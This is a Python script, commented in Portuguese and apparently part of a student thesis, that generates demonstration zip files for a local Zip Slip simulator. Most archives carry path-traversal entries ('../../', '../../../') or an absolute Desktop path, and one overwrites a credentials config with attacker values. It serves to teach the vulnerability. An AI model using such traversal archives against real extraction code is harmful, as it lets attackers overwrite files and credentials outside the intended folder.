# -*- coding: utf-8 -*-
"""
Gerador de arquivos .zip de demonstracao para o Simulador de Zip Slip.

Cria, na pasta ./payloads:

  importacao_legitima.zip   -> arquivo normal (comportamento esperado)
  payload_escape.zip        -> escreve FORA do destino, na raiz do Simulador
  payload_overwrite.zip     -> SOBRESCREVE um arquivo existente (area_sensivel)
  payload_fora_do_app.zip   -> (opcional/agressivo) escreve FORA da pasta Simulador
  payload_desktop.zip       -> usa CAMINHO ABSOLUTO para o Desktop do usuario

Observacao sobre o destino previsto no servidor:
    .../Simulador/area_do_sistema/dados_importados/
Partindo dali, as entradas RELATIVAS fazem:
    ../../                 -> raiz do Simulador
    ../../../              -> pasta "TCC II" (fora do Simulador)

Ja a entrada do payload_desktop usa um CAMINHO ABSOLUTO (ex.:
C:\\Users\\voce\\Desktop\\...). Nesse caso o os.path.join do servidor
descarta o destino previsto e grava diretamente no caminho informado -
a variante de "caminho absoluto" do Zip Slip. Por isso ele e gerado
resolvendo o Desktop real da maquina onde o codigo roda.

Execucao:  python gerar_payloads.py
"""

import os
import zipfile

BASE = os.path.dirname(os.path.abspath(__file__))
SAIDA = os.path.join(BASE, "payloads")


def escrever_zip(nome_zip, entradas, verbose=True):
    """entradas: lista de (nome_dentro_do_zip, conteudo_texto)."""
    os.makedirs(SAIDA, exist_ok=True)
    caminho = os.path.join(SAIDA, nome_zip)
    with zipfile.ZipFile(caminho, "w", zipfile.ZIP_DEFLATED) as z:
        for arcname, conteudo in entradas:
            # Define explicitamente o nome da entrada, inclusive com "../"
            # ou com um caminho absoluto.
            info = zipfile.ZipInfo(arcname)
            z.writestr(info, conteudo)
    if verbose:
        print(f"  gerado: payloads/{nome_zip}")
        for arcname, _ in entradas:
            print(f"           entrada -> {arcname}")


def caminho_desktop():
    """
    Resolve o Desktop do usuario na maquina atual.
    No Windows retorna algo como C:\\Users\\<usuario>\\Desktop.
    """
    home = os.path.expanduser("~")
    return os.path.join(home, "Desktop")


def gerar_desktop(verbose=True):
    """
    Gera o payload de CAMINHO ABSOLUTO apontando para o Desktop real.
    E separado dos demais porque depende do caminho da maquina.
    """
    alvo = os.path.join(caminho_desktop(), "ZIPSLIP_DESKTOP.txt")
    escrever_zip("payload_desktop.zip", [
        (alvo,
         "PROVA DE ZIP SLIP POR CAMINHO ABSOLUTO\n"
         "Este arquivo foi gravado diretamente no Desktop, por meio de uma\n"
         "entrada de .zip contendo um caminho absoluto. O destino previsto\n"
         "da importacao foi completamente ignorado.\n"),
    ], verbose=verbose)
    return alvo


def gerar_base(verbose=True):
    """Gera os payloads que NAO dependem do caminho da maquina."""
    # 1) Importacao legitima - fica dentro do destino previsto.
    escrever_zip("importacao_legitima.zip", [
        ("relatorio.txt",
         "Relatorio de importacao legitima.\n"
         "Este arquivo foi extraido corretamente dentro do destino previsto.\n"),
        ("dados/registro_001.csv", "id,valor\n1,100\n2,250\n"),
    ], verbose=verbose)

    # 2) Escape simples - sobe dois niveis e cai na raiz do Simulador.
    escrever_zip("payload_escape.zip", [
        ("../../ZIPSLIP_PROVA.txt",
         "PROVA DE ZIP SLIP\n"
         "Se voce esta lendo este arquivo na raiz da pasta Simulador,\n"
         "a extracao escapou do diretorio de destino previsto.\n"),
    ], verbose=verbose)

    # 3) Overwrite - sobrescreve o arquivo sensivel pre-existente.
    escrever_zip("payload_overwrite.zip", [
        ("../../area_sensivel/credenciais.conf",
         "# ARQUIVO COMPROMETIDO VIA ZIP SLIP\n"
         "usuario_admin = atacante\n"
         "token_servico = SUBSTITUIDO-PELO-ATAQUE\n"),
    ], verbose=verbose)

    # 4) (Opcional) Fora da pasta Simulador - alcance alem da aplicacao.
    escrever_zip("payload_fora_do_app.zip", [
        ("../../../ZIPSLIP_FORA_DO_SIMULADOR.txt",
         "Este arquivo foi gravado FORA da pasta do Simulador,\n"
         "demonstrando alcance de regioes externas ao diretorio da aplicacao.\n"),
    ], verbose=verbose)


def gerar_todos(verbose=True):
    gerar_base(verbose=verbose)
    gerar_desktop(verbose=verbose)


if __name__ == "__main__":
    print("Gerando payloads de demonstracao...\n")
    gerar_todos()
    print("\nConcluido. Arquivos em: " + SAIDA)
    print("Payload de caminho absoluto aponta para: " +
          os.path.join(caminho_desktop(), "ZIPSLIP_DESKTOP.txt"))
